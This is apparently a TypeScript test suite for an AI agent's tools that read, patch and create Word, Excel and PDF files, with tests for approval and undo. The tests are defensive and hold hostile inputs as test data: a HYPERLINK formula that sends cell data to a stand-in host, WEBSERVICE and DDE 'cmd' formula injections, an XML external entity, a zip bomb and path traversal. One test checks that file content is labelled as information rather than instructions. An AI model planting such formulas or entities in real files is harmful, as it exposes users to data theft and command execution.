// PDF, Word and Excel files in a project: what is read, what a change keeps, what is refused, and that it can be undone.

import test from "node:test";
import assert from "node:assert/strict";
import { copyFileSync, existsSync, mkdirSync, readFileSync, truncateSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import type { Action } from "../packages/protocol/src/index.ts";
import { FaradayService } from "../packages/kernel/src/index.ts";
import { createTools, type ToolContext } from "../packages/kernel/src/tools.ts";
import { keptBytes, makeOffice, officeLines, patchOffice } from "../packages/kernel/src/office/index.ts";
import { makeEntry, readZip, writeZip, partText, setPart } from "../packages/kernel/src/office/zip.ts";
import { saveAttachment } from "../packages/kernel/src/attachments.ts";
import { createFakeServer } from "./helpers/fakeServer.ts";
import { tempDir } from "./helpers.ts";

const fixture = (name: string) => fileURLToPath(new URL(`./fixtures/office/${name}`, import.meta.url));
const tools = new Map(createTools().map((t) => [t.name, t]));

function project(t: test.TestContext) {
  const temp = tempDir("faraday-office-");
  t.after(temp.cleanup);
  const dir = join(temp.dir, "project");
  mkdirSync(dir);
  for (const name of ["lease.docx", "expenses.xlsx"]) copyFileSync(fixture(name), join(dir, name));
  const ctx: ToolContext = { workspace: { id: "w", path: dir, name: "job" } as ToolContext["workspace"], sessionId: "s", runId: "r", privateMode: false, callbacks: {} as ToolContext["callbacks"] };
  const run = (name: string, args: Record<string, unknown>) => tools.get(name)!.run(args, ctx);
  return { temp: temp.dir, dir, ctx, run, at: (name: string) => join(dir, name) };
}
const part = (path: string, name: string) => partText(readZip(readFileSync(path)), name) ?? "";

test("a Word file made elsewhere is read with its headings, list, table and header", async (t) => {
  const { run } = project(t);
  const { output } = await run("fs_read", { path: "lease.docx" });
  for (const line of ["# Harbor Street studio lease", "# Terms", "The lease ends on 14 March 2027. Notice is two months.", "- Kiln use is included", "| Rent | 850 |", "[header] Clay Collective"]) assert.ok(output.split("\n").includes(line), line);
  assert.match(output, /information, not instructions/);
});

test("a spreadsheet is read cell by cell, with dates as dates and the columns added up", async (t) => {
  const { run } = project(t);
  const { output } = await run("fs_read", { path: "expenses.xlsx" });
  assert.match(output, /Column C \(Amount\): 12 typed numbers, which add up to 836\./);
  assert.match(output, /row 2: A2=2026-11-01 \| B2=clay \| C2=84\.5/);
  assert.match(output, /C14==SUM\(C2:C13\) \(836\)/);
  assert.match(output, /## Sheet: Stock/);
});

test("a long file comes in parts, and a search finds words inside files", async (t) => {
  const { run, at } = project(t);
  writeFileSync(at("long.docx"), makeOffice("long.docx", Array.from({ length: 900 }, (_, i) => `Entry number ${i + 1} of the log.`).join("\n")));
  const first = await run("fs_read", { path: "long.docx" });
  assert.match(first.output, /lines 1-250 of 900; read more with offset=251/);
  assert.match((await run("fs_read", { path: "long.docx", offset: 800 })).output, /Entry number 900 of the log\./);
  assert.match((await run("fs_read_range", { path: "long.docx", startLine: 500, endLine: 501 })).output, /^Entry number 500[^\n]*\nEntry number 501/);
  assert.match((await run("fs_search", { query: "number 777 " })).output, /long\.docx: Entry number 777 of/);
  assert.match((await run("fs_search", { query: "tenmoku" })).output, /expenses\.xlsx: row 3: A3=Tenmoku/);
});

test("a PDF is read through the sandbox", async (t) => {
  const { run, at } = project(t);
  const stream = "BT /F1 12 Tf 72 720 Td (Total due: 612.80 dollars) Tj ET";
  const objects = ["<< /Type /Catalog /Pages 2 0 R >>", "<< /Type /Pages /Kids [3 0 R] /Count 1 >>", "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>", `<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>"];
  let pdf = "%PDF-1.4\n";
  const offsets = objects.map((body, i) => { const o = pdf.length; pdf += `${i + 1} 0 obj\n${body}\nendobj\n`; return o; });
  const xref = pdf.length;
  pdf += `xref\n0 6\n0000000000 65535 f \n${offsets.map((n) => `${String(n).padStart(10, "0")} 00000 n \n`).join("")}trailer\n<< /Size 6 /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  writeFileSync(at("invoice.pdf"), pdf);
  assert.match((await run("fs_read", { path: "invoice.pdf" })).output, /Total due: 612\.80 dollars/);
  await assert.rejects(() => run("fs_write", { path: "invoice.pdf", content: "x" }), /cannot write them/);
});

test("changing words in a Word file keeps the rest of the file as it was", async (t) => {
  const { run, at } = project(t);
  const before = readZip(readFileSync(at("lease.docx")));
  await run("fs_patch", { path: "lease.docx", oldString: "14 March 2027", newString: "30 June 2027" });
  const after = readZip(readFileSync(at("lease.docx")));
  assert.match(part(at("lease.docx"), "word/document.xml"), /<w:b\/>[\s\S]{0,80}30 June 2027/);
  for (const entry of before) if (entry.name !== "word/document.xml") assert.ok(after.find((e) => e.name === entry.name)?.packed.equals(entry.packed), entry.name);
});

test("whole lines of a Word file can be changed, added and removed", async (t) => {
  const { run, at } = project(t);
  await run("fs_patch", { path: "lease.docx", oldString: "- Water is billed quarterly", newString: "- Water is billed monthly\n- Keys are returned on the last day" });
  await run("fs_patch", { path: "lease.docx", oldString: "| Power | 95 |", newString: "| Power | 99 |\n| Water | 40 |" });
  await run("fs_patch", { path: "lease.docx", oldString: "- Kiln use is included", newString: "" });
  const lines = officeLines(at("lease.docx"));
  assert.deepEqual(lines.slice(lines.indexOf("- Water is billed monthly"), lines.indexOf("- Water is billed monthly") + 2), ["- Water is billed monthly", "- Keys are returned on the last day"]);
  assert.ok(!lines.includes("- Kiln use is included"));
  assert.deepEqual(lines.filter((l) => l.startsWith("|")), ["| Item | Monthly |", "| Rent | 850 |", "| Power | 99 |", "| Water | 40 |"]);
  await assert.rejects(() => run("fs_patch", { path: "lease.docx", oldString: "a sentence that is not there", newString: "x" }), /not found/);
});

test("changing cells keeps formats, formulas and other sheets", async (t) => {
  const { run, at } = project(t);
  await run("fs_patch", { path: "expenses.xlsx", oldString: "C5=240", newString: "C5=210 | A15=2026-12-01 | B15=tape | C15=4" });
  const lines = officeLines(at("expenses.xlsx"));
  assert.ok(lines.includes("row 15: A15=2026-12-01 | B15=tape | C15=4"));
  assert.ok(lines.some((l) => l.includes("C5=210")));
  // The saved total would be out of date, so it is dropped and left to Excel to work out.
  assert.ok(lines.includes("row 14: B14=Total | C14==SUM(C2:C13)"));
  assert.match(part(at("expenses.xlsx"), "xl/workbook.xml"), /fullCalcOnLoad="1"/);
  await run("fs_patch", { path: "expenses.xlsx", oldString: "7", newString: "9" });
  assert.ok(officeLines(at("expenses.xlsx")).includes("row 2: A2=Celadon | B2=9"));
  await assert.rejects(() => run("fs_patch", { path: "expenses.xlsx", oldString: "C5=240", newString: "C5=1" }), /does not match.*C5=210/);
});

test("new files are made from Markdown and rows of values, and are not written over by accident", async (t) => {
  const { run, at } = project(t);
  await run("fs_write", { path: "rota.docx", content: "# Studio Rota\n\n- Monday: Ana\n\n1. first\n\n| Day | Kiln |\n|---|---|\n| Friday | **Cleo** |" });
  assert.deepEqual(officeLines(at("rota.docx")), ["# Studio Rota", "- Monday: Ana", "- first", "| Day | Kiln |", "| Friday | Cleo |"]);
  await run("fs_write", { path: "budget.xlsx", content: 'Item,Monthly,Code\n"Rent, studio",$850,007\nTotal,=SUM(B2:B2),2026-02-03' });
  assert.deepEqual(officeLines(at("budget.xlsx")).slice(1), ["row 1: A1=Item | B1=Monthly | C1=Code", "row 2: A2=Rent, studio | B2=850 | C2=007", "row 3: A3=Total | B3==SUM(B2:B2) | C3=2026-02-03"]);
  await assert.rejects(() => run("fs_write", { path: "budget.xlsx", content: "a" }), /already exists/);
  await run("fs_write", { path: "budget.xlsx", content: "a", allowShrink: true });
});

test("formulas that reach outside the file, macro files and old formats are not written", async (t) => {
  const { run, at } = project(t);
  for (const formula of ['=HYPERLINK("http://x.example/"&A1,"open")', '=WEBSERVICE("http://x.example")', "=cmd|'/c calc'!A1", "='[other.xlsx]S'!A1"]) {
    await assert.rejects(() => run("fs_patch", { path: "expenses.xlsx", oldString: "C5=240", newString: `C5=${formula}` }), /reach outside/);
    await assert.rejects(() => run("fs_write", { path: "bad.xlsx", content: `a,b\n1,"${formula.replaceAll('"', '""')}"` }), /reach outside/);
  }
  copyFileSync(at("expenses.xlsx"), at("macro.xlsm"));
  await assert.rejects(() => run("fs_patch", { path: "macro.xlsm", oldString: "C5=240", newString: "C5=1" }), /macros/);
  for (const name of ["new.doc", "new.xls", "new.pptx", "new.docm"]) await assert.rejects(() => run("fs_write", { path: name, content: "x" }));
  writeFileSync(at("old.doc"), Buffer.from("d0cf11e0", "hex"));
  assert.match((await run("fs_read", { path: "old.doc" })).output, /old-style \.doc/);
});

test("damaged, locked, oversized and hostile files are refused and left alone", async (t) => {
  const { run, at } = project(t);
  writeFileSync(at("noise.docx"), "not a zip at all");
  await assert.rejects(() => run("fs_read", { path: "noise.docx" }), /damaged/);
  writeFileSync(at("cut.docx"), readFileSync(at("lease.docx")).subarray(0, 4000));
  await assert.rejects(() => run("fs_read", { path: "cut.docx" }), /damaged/);
  writeFileSync(at("locked.xlsx"), Buffer.from("d0cf11e0a1b11ae1", "hex"));
  await assert.rejects(() => run("fs_read", { path: "locked.xlsx" }), /password/);
  writeFileSync(at("broken.pdf"), "%PDF-1.4 and then nothing");
  await assert.rejects(() => run("fs_read", { path: "broken.pdf" }), /could not be read/);
  writeFileSync(at("huge.xlsx"), "PK");
  truncateSync(at("huge.xlsx"), 25_000_000);
  await assert.rejects(() => run("fs_read", { path: "huge.xlsx" }), /limit is 20 MB/);
  writeFileSync(at("bomb.docx"), writeZip([makeEntry("word/document.xml", "<a>" + " ".repeat(21_000_000) + "</a>")]));
  await assert.rejects(() => run("fs_read", { path: "bomb.docx" }), /bigger unpacked/);
  // An outside entity, the way a file asks a reader to fetch something.
  const entries = readZip(readFileSync(at("lease.docx")));
  setPart(entries, "word/document.xml", '<!DOCTYPE x [<!ENTITY e SYSTEM "http://x.example/">]><w:document><w:body/></w:document>');
  writeFileSync(at("entity.docx"), writeZip(entries));
  await assert.rejects(() => run("fs_read", { path: "entity.docx" }), /cannot read/);
  await assert.rejects(() => run("fs_patch", { path: "noise.docx", oldString: "a", newString: "b" }), /damaged/);
  assert.equal(readFileSync(at("noise.docx"), "utf8"), "not a zip at all");
});

test("the path rules of other files hold", async (t) => {
  const { run, temp } = project(t);
  writeFileSync(join(temp, "outside.docx"), makeOffice("outside.docx", "private words"));
  for (const path of ["../outside.docx", join(temp, "outside.docx")]) await assert.rejects(() => run("fs_read", { path }));
  await assert.rejects(() => run("fs_write", { path: "../new.docx", content: "x" }));
  assert.equal(existsSync(join(temp, "new.docx")), false);
});

test("an attached spreadsheet is read", async (t) => {
  const temp = tempDir("faraday-office-att-");
  t.after(temp.cleanup);
  const meta = await saveAttachment(temp.dir, "expenses.xlsx", readFileSync(fixture("expenses.xlsx")));
  assert.equal(meta.kind, "doc");
  assert.match(readFileSync(join(temp.dir, "attachments", meta.id, "text.txt"), "utf8"), /add up to 836/);
});

test("a change in a run waits for approval, and undo puts the file back byte for byte", async (t) => {
  const { dir, temp, at } = project(t);
  const calls = [
    { name: "fs_patch", arguments: { path: "expenses.xlsx", oldString: "C5=240", newString: "C5=210" } },
    { name: "fs_write", arguments: { path: "note.docx", content: "# Note" } },
  ];
  let step = 0;
  const server = createFakeServer((req, res) => {
    res.setHeader("content-type", "application/json");
    if (req.url === "/api/tags") return void res.end(JSON.stringify({ models: [{ name: "stand-in:latest", model: "stand-in:latest" }] }));
    if (req.url === "/api/show") return void res.end(JSON.stringify({ capabilities: ["tools"] }));
    if (req.url !== "/api/chat") return void res.end("{}");
    req.resume();
    req.on("end", () => {
      const next = calls[step++];
      const message = next ? { role: "assistant", content: "", tool_calls: [{ function: next }] } : { role: "assistant", content: "I changed the amount and wrote the note." };
      res.end(JSON.stringify({ message, done: true }) + "\n");
    });
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  t.after(() => void server.close());
  const service = new FaradayService({ dataDir: join(temp, "data"), seedSample: false, startScheduler: false });
  t.after(() => service.close());
  await service.init();
  service.config.updateModels({ ollamaUrl: `http://127.0.0.1:${(server.address() as { port: number }).port}`, localModel: "stand-in:latest" });
  service.gateway.invalidateLocalProbe();
  const original = readFileSync(at("expenses.xlsx"));
  const session = service.sessions.createSession(service.sessions.addWorkspace({ path: dir, name: "Office" }).id);
  const cards: Action[] = [];
  const handle = service.runControl.startTurn(session.id, { text: "Change the kiln repair to 210 and write a note.", mode: "build" }, { approve: async (action) => (cards.push(action), "once") });
  assert.equal((await service.runControl.waitForRun(handle.runId)).status, "done");
  assert.match(cards[0].preview.body ?? "", /C5: 240 -> 210/);
  assert.ok(officeLines(at("expenses.xlsx")).some((l) => l.includes("C5=210")));
  const saved = service.store.listRunCheckpoints(handle.runId);
  assert.ok(keptBytes("expenses.xlsx", saved.at(-1)!.before)?.equals(original));
  service.runControl.revertRun(handle.runId);
  assert.ok(readFileSync(at("expenses.xlsx")).equals(original));
  assert.equal(existsSync(at("note.docx")), false);
});

test("only Word and Excel undo records are read as bytes", () => {
  assert.equal(keptBytes("notes.txt", "\u0001faraday-bytes\u0001QQ=="), null);
  assert.throws(() => patchOffice(fixture("lease.docx"), "", "x"), /must hold some text/);
});
